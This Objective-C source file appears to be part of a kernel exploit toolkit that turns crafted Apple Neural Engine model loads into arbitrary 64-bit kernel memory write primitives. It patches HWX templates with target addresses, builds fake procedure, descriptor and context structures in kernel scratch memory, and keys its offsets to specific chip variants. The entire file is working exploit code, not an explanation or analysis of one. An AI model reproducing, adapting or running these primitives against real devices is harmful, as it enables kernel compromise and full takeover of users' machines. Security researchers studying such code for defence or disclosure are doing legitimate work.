#import "krw_internal.h"

#import <string.h>
#import <unistd.h>

// These byte offsets describe the verified HWX templates and the target-owned
// 12 KiB scratch range used by zero and exact writes.
static const uint64_t kZeroRedirectProcedureOffset = 0x2500ULL;
static const uint64_t kZeroRedirectVectorOffset = 0x2620ULL;
static const uint64_t kZeroRedirectDescriptorOffset = 0x2640ULL;

static const uint64_t kExactFakeProcedureOffset = 0x2b38ULL;
static const uint64_t kExactFakeContextOffset = 0x2d30ULL;
static const uint64_t kExactStateVectorOffset = 0x2e10ULL;
static const uint64_t kExactStateVectorEndOffset = 0x2e60ULL;
static const uint64_t kExactStateOffset = 0x700ULL;
static const NSUInteger kExactStateCount = 9;
static const uint64_t kExactStateStride = 0x10ULL;
static const uint64_t kExactDescriptorVectorOffset = 0x2748ULL;
static const NSUInteger kExactBindVectorCapacity = 2;
static const uint64_t kExactBindSentinelDescriptorOffset = 0x28a0ULL;
static const uint64_t kExactBindSentinelMetadataOffset = 0x2920ULL;
static const uint64_t kExactDescriptorOffset = 0x2e80ULL;
static const uint64_t kExactMetadataVectorOffset = 0x2ef8ULL;
static const uint64_t kExactMetadataOffset = 0x2f00ULL;
static const uint64_t kExactTriplesOffset = 0x2f58ULL;
static const uint64_t kExactLogVectorOffset = 0x2980ULL;
static const uint64_t kExactLogBufferOffset = 0x29d0ULL;
static const uint64_t kExactLogRecordSize = 0x30ULL;
static const uint64_t kExactScratchEndOffset = 0x2fe8ULL;

static BOOL completed_load(KRWModelLoadResult* result) {
    return result && !result.exceptionRaised && result.loaded && result.programHandle != 0;
}

static BOOL completed_load_with_shape(KRWModelLoadResult* result, uint32_t inputs, uint32_t outputs) {
    return completed_load(result) && result.numInputs == inputs && result.numOutputs == outputs;
}

@interface KRWContext (ANEWritePrivate)
- (BOOL)validateAlignedWriteAddress:(uint64_t)address;
- (BOOL)expectedFailResult:(KRWModelLoadResult*)result op:(NSString*)op;
- (BOOL)prepareZeroRedirectScratch;
@end

@implementation KRWContext (ANEWrite)

#pragma mark - Write primitives

- (BOOL)validateAlignedWriteAddress:(uint64_t)address {
    if (!self.ready) return [self fail:@"krw not initialized"];
    if (!krw_is_kernel_address(address) || (address & 7)) {
        return [self fail:[NSString stringWithFormat:@"write address is not canonical/aligned: %@", krw_hex(address)]];
    }
    return YES;
}

- (BOOL)expectedFailResult:(KRWModelLoadResult*)result op:(NSString*)op {
    NSNumber* underlying = [result.loadError.userInfo[@"_ANEErrorUnderlyingStatus"] isKindOfClass:NSNumber.class] ? result.loadError.userInfo[@"_ANEErrorUnderlyingStatus"] : nil;
    NSNumber* stage = [result.loadError.userInfo[@"_ANEErrorLoadStage"] isKindOfClass:NSNumber.class] ? result.loadError.userInfo[@"_ANEErrorLoadStage"] : nil;
    BOOL expected = result && !result.exceptionRaised && !result.loaded && result.programHandle == 0 && result.loadError && [result.loadError.domain isEqualToString:@"com.apple.appleneuralengine"] &&
                    (result.loadError.code == 53 || result.loadError.code == 59) && underlying.unsignedIntValue == 1 && stage.unsignedIntValue == 4;
    if (!expected) {
        return [self fail:[NSString stringWithFormat:@"%@ did not reach the pinned post-store failure: loaded=%d handle=%llu error=%@", op, result.loaded, result.programHandle,
                                                     result.loadError.localizedDescription ?: @"missing-result"]];
    }
    return YES;
}

- (BOOL)prepareZeroRedirectScratch {
    if (_target.zeroMapLayout.pairCount != 2 || _zeroRedirectScratchReady) return YES;
    const uint64_t base = self.scratchAddress;
    const uint64_t procedure = base + kZeroRedirectProcedureOffset;
    const uint64_t vector = base + kZeroRedirectVectorOffset;
    const uint64_t descriptor = base + kZeroRedirectDescriptorOffset;
    uint64_t scratchEnd = 0;
    if (!krw_is_kernel_address(base) || __builtin_add_overflow(base, _layout.scratchSize, &scratchEnd) || _layout.scratchSize < 0x2710 || descriptor + 0x78 > scratchEnd) {
        return [self fail:@"zero redirect exceeds its scratch contract"];
    }
    typedef struct {
        uint64_t address;
        uint64_t value;
    } ZeroRedirectWrite;
    const ZeroRedirectWrite writes[] = {
        // Publish an empty bind range because this object persists in scratch.
        // A stale entry can otherwise reach descriptor->name at byte 0x68.
        {procedure + 0xd0, vector},
        {procedure + 0xd8, vector},
        {procedure + 0xe0, vector},
        {procedure + 0x100, vector},
        {procedure + 0x108, vector + sizeof(uint64_t)},
        {procedure + 0x110, vector + sizeof(uint64_t)},
        {vector, descriptor},
        // Resource kind 10 returns without storing through x4.
        {descriptor + 0x30, 10ULL << 16},
    };
    for (NSUInteger i = 0; i < sizeof(writes) / sizeof(writes[0]); ++i) {
        if (![self write64MaxAtAddress:writes[i].address value:writes[i].value loadResult:NULL]) {
            return NO;
        }
    }
    _zeroRedirectScratchReady = YES;
    return YES;
}

- (BOOL)zero64AtAddress:(uint64_t)address loadResult:(KRWModelLoadResult* _Nullable* _Nullable)loadResult {
    if (loadResult) *loadResult = nil;
    if (![self validateAlignedWriteAddress:address]) return NO;
    if (_target.zeroMapLayout.pairCount == 2 && ![self prepareZeroRedirectScratch]) return NO;
    if (_zeroTemplate.length != _target.zeroWrite.size || _target.zeroMapLayout.pairCount == 0 || _target.zeroMapLayout.pairCount > KRWMaximumZeroMapPairs) {
        return [self fail:@"zero64 template layout is unavailable"];
    }
    uint64_t encoded = 0;
    if (__builtin_add_overflow(address, 0x80ULL, &encoded)) {
        return [self fail:@"zero64 target overflow"];
    }
    NSMutableData* model = [_zeroTemplate mutableCopy];
    if (_target.zeroMapLayout.pairCount == 2) {
        const uint64_t redirect = self.scratchAddress + kZeroRedirectProcedureOffset;
        for (NSUInteger i = 0; i < 2; ++i) {
            if (!krw_write_u32(model, _target.zeroMapLayout.redirectLowMapFileOffsets[i] + 0x9c, (uint32_t)redirect) ||
                !krw_write_u32(model, _target.zeroMapLayout.redirectHighMapFileOffsets[i] + 0x9c, (uint32_t)(redirect >> 32))) {
                return [self fail:@"zero64 redirect patch failed"];
            }
        }
    }
    for (uint32_t i = 0; i < _target.zeroMapLayout.pairCount; ++i) {
        if (!krw_write_u32(model, _target.zeroMapLayout.lowMapFileOffsets[i] + 0x9c, (uint32_t)encoded) ||
            !krw_write_u32(model, _target.zeroMapLayout.highMapFileOffsets[i] + 0x9c, (uint32_t)(encoded >> 32))) {
            return [self fail:@"zero64 target patch failed"];
        }
    }
    KRWModelLoadResult* result = [_transport loadModelData:model operation:@"zero"];
    if (!result) return [self fail:_transport.errorMessage ?: @"zero64 transport failure"];
    // Completed native graphs must match their confirmed input/output shape.
    const BOOL cleanCompletion = !result.loadError;
    const BOOL h12Completed = _target.aneSubtype == 3 && _target.zeroMapLayout.pairCount == 1 && cleanCompletion && completed_load_with_shape(result, 8, 1);
    const BOOL s6Completed = _target.aneSubtype == 6 && _target.zeroMapLayout.pairCount == 1 && cleanCompletion && completed_load_with_shape(result, 10, 1);
    const BOOL h13Completed = _target.aneSubtype == 4 && _target.zeroMapLayout.pairCount == 2 && cleanCompletion && completed_load(result);
    // The H16 redirect carrier is the only other plan confirmed to complete.
    const BOOL confirmedCompleted = _target.aneSubtype == 7 && _target.zeroMapLayout.pairCount == 2 && cleanCompletion && completed_load(result);
    if (!h12Completed && !s6Completed && !h13Completed && !confirmedCompleted && ![self expectedFailResult:result op:@"zero64"]) return NO;
    if (loadResult) *loadResult = result;
    return YES;
}

- (BOOL)write64MaxAtAddress:(uint64_t)address value:(uint64_t)value loadResult:(KRWModelLoadResult* _Nullable* _Nullable)loadResult {
    if (loadResult) *loadResult = nil;
    if (!self.ready) return [self fail:@"krw not initialized"];
    if (!krw_is_kernel_range(address, sizeof(uint64_t))) {
        return [self fail:[NSString stringWithFormat:@"max-write address is not a canonical eight-byte window: %@", krw_hex(address)]];
    }
    if (_target.writeLowPlane == 0 || _target.writeHighPlane == 0) {
        return [self fail:@"write carrier is not resolved for this kernel"];
    }
    if (_writeTemplate.length != _target.maximumWrite.size) {
        return [self fail:@"write64_max template scalar mismatch"];
    }
    NSMutableData* model = _writeModelScratch;
    const NSUInteger lowMap = krw_maximum_write_layout.targetMapFileOffsets[0];
    const NSUInteger highMap = krw_maximum_write_layout.targetMapFileOffsets[1];
    const NSUInteger valueOffset = krw_maximum_write_layout.valueLowFileOffset;
    if (!krw_write_u32(model, lowMap + 0x64, _target.writeLowPlane) || !krw_write_u32(model, lowMap + 0x9c, (uint32_t)address) || !krw_write_u32(model, highMap + 0x64, _target.writeHighPlane) ||
        !krw_write_u32(model, highMap + 0x9c, (uint32_t)(address >> 32)) || !krw_write_u32(model, valueOffset, (uint32_t)value) || !krw_write_u32(model, valueOffset + 8, (uint32_t)(value >> 32)) ||
        !krw_write_u64(model, krw_maximum_write_layout.loadControlFileOffset, 0)) {
        return [self fail:@"write64_max model patch failed"];
    }
    KRWModelLoadResult* result = [_transport loadModelData:model operation:@"max"];
    if (!result) return [self fail:_transport.errorMessage ?: @"write64_max transport failure"];
    const BOOL shapedCompletion = completed_load_with_shape(result, 7, 1);
    const BOOL redirectCompleted = _target.zeroMapLayout.pairCount == 2 && shapedCompletion;
    const BOOL s6Completed = _target.aneSubtype == 6 && _target.writeLowPlane == 93 && shapedCompletion;
    if (!redirectCompleted && !s6Completed && ![self expectedFailResult:result op:@"write64_max"]) return NO;
    if (loadResult) *loadResult = result;
    return YES;
}

- (BOOL)composedWrite64AtAddress:(uint64_t)address
                           value:(uint64_t)value
                  zeroLoadResult:(KRWModelLoadResult* _Nullable* _Nullable)zeroLoadResult
                   maxLoadResult:(KRWModelLoadResult* _Nullable* _Nullable)maxLoadResult {
    if (zeroLoadResult) *zeroLoadResult = nil;
    if (maxLoadResult) *maxLoadResult = nil;
    if (![self validateAlignedWriteAddress:address]) return NO;
    if (![self zero64AtAddress:address loadResult:zeroLoadResult]) return NO;
    if (value == 0) return YES;
    if (![self write64MaxAtAddress:address value:value loadResult:maxLoadResult]) return NO;
    return YES;
}

#pragma mark - Exact write context

- (BOOL)prepareExactWriteScratch {
    _exactScratchReady = NO;
    const uint64_t base = self.scratchAddress;
    uint64_t scratchEnd = 0;
    uint64_t traceCounter = 0;
    if (!krw_is_kernel_address(base) || __builtin_add_overflow(base, _layout.scratchSize, &scratchEnd) || _layout.scratchSize < kExactScratchEndOffset ||
        __builtin_add_overflow(_layout.traceRingCounter, self.slide, &traceCounter) || !krw_is_kernel_address(traceCounter)) {
        return [self fail:@"exact-write graph exceeds pinned writable scratch"];
    }
    const uint64_t context = base + kExactFakeContextOffset;
    const uint64_t stateVector = base + kExactStateVectorOffset;
    const uint64_t state = base + kExactStateOffset;
    const uint64_t procedure = base + kExactFakeProcedureOffset;
    const uint64_t descriptorVector = base + kExactDescriptorVectorOffset;
    const uint64_t descriptor = base + kExactDescriptorOffset;
    const uint64_t bindDescriptorVector = base + KRWExactBindSentinelVectorOffset;
    const uint64_t bindDescriptor = base + kExactBindSentinelDescriptorOffset;
    const uint64_t bindMetadata = base + kExactBindSentinelMetadataOffset;
    const uint64_t metadataVector = base + kExactMetadataVectorOffset;
    const uint64_t metadata = base + kExactMetadataOffset;
    const uint64_t triples = base + kExactTriplesOffset;
    const uint64_t logVector = base + kExactLogVectorOffset;
    const uint64_t logBuffer = base + kExactLogBufferOffset;
    const uint64_t logRecordCapacity = 1;
    const uint64_t logBufferEnd = logBuffer + logRecordCapacity * kExactLogRecordSize;
    const BOOL h12NaturalZero = _target.aneSubtype == 3;
    NSCAssert(kExactStateVectorOffset + (kExactStateCount + 1) * sizeof(uint64_t) <= kExactStateVectorEndOffset && kExactStateOffset >= 0x700 &&
                  kExactStateOffset + kExactStateCount * kExactStateStride <= KRWScratchChildAOffset,
              @"exact state vector/cache packing is outside protected gaps");
    NSCAssert(kExactDescriptorVectorOffset >= KRWScratchAuxOffset + 0xb0 && kExactDescriptorVectorOffset + kExactBindVectorCapacity * sizeof(uint64_t) <= kExactFakeProcedureOffset &&
                  kExactBindSentinelMetadataOffset + 0x58 <= kExactLogVectorOffset && kExactLogVectorOffset + 0x50 <= kExactLogBufferOffset &&
                  kExactLogBufferOffset + kExactLogRecordSize <= kExactFakeProcedureOffset && kExactTriplesOffset + 0x18 <= kExactScratchEndOffset && (KRWReversibleScratchOffset & 7) == 0 &&
                  kExactDescriptorVectorOffset + kExactBindVectorCapacity * sizeof(uint64_t) <= KRWReversibleScratchOffset &&
                  KRWReversibleScratchOffset + KRWReversibleScratchSpan <= KRWExactBindSentinelVectorOffset &&
                  KRWExactBindSentinelVectorOffset + kExactBindVectorCapacity * sizeof(uint64_t) <= kExactBindSentinelDescriptorOffset &&
                  kExactBindSentinelDescriptorOffset + 0x78 <= kExactBindSentinelMetadataOffset && kExactBindSentinelMetadataOffset + 0x58 <= kExactFakeProcedureOffset,
              @"exact descriptor/graph packing is outside protected scratch");
    if (!h12NaturalZero && ![self zero64AtAddress:traceCounter loadResult:NULL]) return NO;
    BOOL (^writeScratch)(uint64_t, uint64_t) = ^BOOL(uint64_t address, uint64_t value) {
      if (h12NaturalZero && value == 0) return YES;
      BOOL smallH12Scalar = h12NaturalZero && (value == 1 || value == 10);
      return smallH12Scalar ? [self write64MaxAtAddress:address value:value loadResult:NULL] : [self composedWrite64AtAddress:address value:value zeroLoadResult:NULL maxLoadResult:NULL];
    };
#define EXACT_SCRATCH_WRITE(a, v)               \
    do {                                        \
        if (!writeScratch((a), (v))) return NO; \
    } while (0)
    const uint64_t zeroFields[] = {
        context + 0x18,      procedure,         procedure + 0xa0,  procedure + 0xa8,      procedure + 0xb0,      procedure + 0xb8,      procedure + 0xc0,
        procedure + 0x148,   procedure + 0x150, procedure + 0x1f0, descriptor + 0x38,     descriptor + 0x48,     descriptor + 0x60,     metadata + 0x08,
        metadata + 0x48,     metadata + 0x50,   triples,           triples + 8,           triples + 0x10,        logVector + 0x20,      logVector + 0x28,
        logVector + 0x30,    logVector + 0x38,  logVector + 0x40,  bindDescriptor + 0x38, bindDescriptor + 0x60, bindDescriptor + 0x70, bindMetadata + 0x48,
        bindMetadata + 0x50,
    };
    for (NSUInteger i = 0; i < sizeof(zeroFields) / sizeof(zeroFields[0]); ++i) EXACT_SCRATCH_WRITE(zeroFields[i], 0);
    EXACT_SCRATCH_WRITE(context + 0xa0, stateVector);
    EXACT_SCRATCH_WRITE(context + 0xa8, stateVector + kExactStateCount * sizeof(uint64_t));
    // Slots 0 through 8 hold parser caches. Slot 9 receives one owned state.
    EXACT_SCRATCH_WRITE(context + 0xb0, stateVector + (kExactStateCount + 1) * sizeof(uint64_t));
    // Keep the packed plane name and kind inside a non-wrapping interval.
    EXACT_SCRATCH_WRITE(context + 0xd8, 1);
    // Every rebuilt record vector starts at index 0. Reusing index 9 would fail
    // the later nine-record builder's strict index bound.
    for (NSUInteger i = 0; i < kExactStateCount; ++i) {
        const uint64_t laneState = state + i * kExactStateStride;
        EXACT_SCRATCH_WRITE(stateVector + i * sizeof(uint64_t), laneState);
        // Byte 0 is valid; the three cached indices remain zero.
        EXACT_SCRATCH_WRITE(laneState, 1);
        EXACT_SCRATCH_WRITE(laneState + 8, 0);
    }
    EXACT_SCRATCH_WRITE(procedure + 0x40, logVector);
    EXACT_SCRATCH_WRITE(procedure + 0x50, triples);
    EXACT_SCRATCH_WRITE(procedure + 0x58, triples + 0x18);
    // This one-entry vector writes through the range at procedure+0x118.
    EXACT_SCRATCH_WRITE(procedure + 0x100, descriptorVector);
    EXACT_SCRATCH_WRITE(procedure + 0x108, descriptorVector + 8);
    // Controls replace +0x118/+0x120 with the requested output interval.
    EXACT_SCRATCH_WRITE(procedure + 0x130, metadataVector);
    EXACT_SCRATCH_WRITE(procedure + 0x138, metadataVector + 8);
    EXACT_SCRATCH_WRITE(descriptorVector, descriptor);
    // Resource kind 2 selects helper type 9.
    EXACT_SCRATCH_WRITE(descriptor + 0x30, 2ULL << 16);
    EXACT_SCRATCH_WRITE(metadataVector, metadata);
    // The type-10 sentinel uses a separate descriptor and metadata pair.
    // begin/current/end at +0x08/+0x10/+0x18 select the empty-vector path.
    EXACT_SCRATCH_WRITE(logVector + 0x08, logBufferEnd);
    EXACT_SCRATCH_WRITE(logVector + 0x18, logBufferEnd);
    EXACT_SCRATCH_WRITE(logVector + 0x48, 0x3f800000ULL);
    for (NSUInteger i = 1; i < kExactBindVectorCapacity; ++i) {
        EXACT_SCRATCH_WRITE(descriptorVector + i * sizeof(uint64_t), descriptor);
    }
    for (NSUInteger i = 0; i < kExactBindVectorCapacity; ++i) {
        EXACT_SCRATCH_WRITE(bindDescriptorVector + i * sizeof(uint64_t), bindDescriptor);
    }
    EXACT_SCRATCH_WRITE(procedure + KRWExactBindVectorOffset, bindDescriptorVector);
    EXACT_SCRATCH_WRITE(procedure + KRWExactBindVectorOffset + 8, bindDescriptorVector + kExactBindVectorCapacity * sizeof(uint64_t));
    EXACT_SCRATCH_WRITE(bindDescriptor + 0x30, 2ULL << 16);
    EXACT_SCRATCH_WRITE(bindDescriptor + 0x48, bindMetadata);
    // Type 10 skips the bind. Type 9 remains exclusive to exact output.
    EXACT_SCRATCH_WRITE(bindMetadata + 0x08, 10);
    EXACT_SCRATCH_WRITE(context + 0x28, 0x40000);
#undef EXACT_SCRATCH_WRITE
    [self emit:@"KRW persistent carrier state ready"];
    _exactScratchReady = YES;
    return YES;
}

- (BOOL)write64ExactAtAddress:(uint64_t)address value:(uint64_t)value {
    if (![self validateAlignedWriteAddress:address]) return NO;
    uint64_t targetEnd = 0;
    if (!krw_is_kernel_range(address, sizeof(uint64_t)) || __builtin_add_overflow(address, sizeof(uint64_t), &targetEnd)) {
        return [self fail:@"write64_exact target window overflow"];
    }
    const BOOL h12DirectZero = _target.aneSubtype == 3 && value == 0;
    if (_target.transientZeroWrite && !h12DirectZero) {
        // Zero then max writes an exact value; UINT64_MAX needs no clear.
        const BOOL transientTargetZero = value != UINT64_MAX;
        BOOL issued = transientTargetZero ? [self composedWrite64AtAddress:address value:value zeroLoadResult:NULL maxLoadResult:NULL] : [self write64MaxAtAddress:address value:value loadResult:NULL];
        if (!issued) return NO;
        // Two-map loads need their measured 1.2 second visibility window.
        if (_target.zeroMapLayout.pairCount == 2) {
            usleep(1200 * 1000);
        }
        return YES;
    }
    if (!_exactScratchReady && ![self prepareExactWriteScratch]) return NO;
    // [UINT64_MAX, UINT64_MAX+1) wraps, so use the max carrier directly.
    if (value == UINT64_MAX) {
        if (![self write64MaxAtAddress:address value:value loadResult:NULL]) return NO;
        return YES;
    }
    const uint64_t base = self.scratchAddress;
    const uint64_t context = base + kExactFakeContextOffset;
    const uint64_t procedure = base + kExactFakeProcedureOffset;
    const uint64_t descriptor = base + kExactDescriptorOffset;
    const uint64_t bindDescriptor = base + kExactBindSentinelDescriptorOffset;
    const uint64_t logVector = base + kExactLogVectorOffset;
    const uint64_t logBuffer = base + kExactLogBufferOffset;
    uint64_t traceCounter = 0;
    if (__builtin_add_overflow(_layout.traceRingCounter, self.slide, &traceCounter) || !krw_is_kernel_address(traceCounter) ||
        (!h12DirectZero && ![self zero64AtAddress:traceCounter loadResult:NULL])) {
        _exactScratchReady = NO;
        return NO;
    }
    BOOL (^writeControl)(uint64_t, uint64_t) = ^BOOL(uint64_t controlAddress, uint64_t controlValue) {
      BOOL smallH12Control = h12DirectZero && controlValue == 1 && controlAddress == procedure + 0xa0;
      return smallH12Control ? [self write64MaxAtAddress:controlAddress value:controlValue loadResult:NULL]
                             : [self composedWrite64AtAddress:controlAddress value:controlValue zeroLoadResult:NULL maxLoadResult:NULL];
    };
#define EXACT_CONTROL(a, v)            \
    do {                               \
        if (!writeControl((a), (v))) { \
            _exactScratchReady = NO;   \
            return NO;                 \
        }                              \
    } while (0)
    if (!h12DirectZero) {
        EXACT_CONTROL(context + 0xd0, value);
        EXACT_CONTROL(descriptor + 0x70, value);
        EXACT_CONTROL(bindDescriptor + 0x70, value);
    }
    // +0x118/+0x120 is the complete output byte range.
    EXACT_CONTROL(procedure + 0x118, address);
    EXACT_CONTROL(procedure + 0x120, targetEnd);
    EXACT_CONTROL(logVector + 0x10, logBuffer);
    // Publish the live descriptor count last.
    EXACT_CONTROL(procedure + 0xa0, 1);
#undef EXACT_CONTROL
    // Wait for every two-map control store before consuming the graph again.
    if (_target.zeroMapLayout.pairCount == 2) {
        usleep(1200 * 1000);
    }
    if (_exactWriteTemplate.length != _target.exactWrite.size) {
        _exactScratchReady = NO;
        return [self fail:@"write64_exact template scalar mismatch"];
    }
    NSMutableData* model = [_exactWriteTemplate mutableCopy];
    // The profile records the caller-procedure plane for its graph variant.
    const uint32_t callerProcedureLowPlane = _target.exactCallerProcedureLowPlane;
    const uint32_t callerProcedureHighPlane = callerProcedureLowPlane + 1;
    const NSUInteger* maps = krw_exact_write_layout.mapFileOffsets;
    BOOL patched = krw_write_u32(model, maps[0] + 0x9c, (uint32_t)context) && krw_write_u32(model, maps[1] + 0x9c, (uint32_t)(context >> 32)) &&
                   krw_write_u32(model, maps[2] + 0x9c, (uint32_t)procedure) && krw_write_u32(model, maps[3] + 0x9c, (uint32_t)(procedure >> 32)) &&
                   krw_write_u32(model, maps[4] + 0x9c, (uint32_t)procedure) && krw_write_u32(model, maps[5] + 0x9c, (uint32_t)(procedure >> 32)) &&
                   krw_write_u32(model, maps[4] + 0x64, callerProcedureLowPlane) && krw_write_u32(model, maps[5] + 0x64, callerProcedureHighPlane) &&
                   krw_write_u64(model, krw_exact_write_layout.loadControlFileOffset, 0);
    if (!patched) {
        _exactScratchReady = NO;
        return [self fail:@"write64_exact model patch failed"];
    }
    KRWModelLoadResult* result = [_transport loadModelData:model operation:@"exact"];
    if (!result) {
        _exactScratchReady = NO;
        return [self fail:_transport.errorMessage ?: @"write64_exact transport failure"];
    }
    if (![self expectedFailResult:result op:@"write64_exact"]) {
        _exactScratchReady = NO;
        return NO;
    }
    return YES;
}

@end
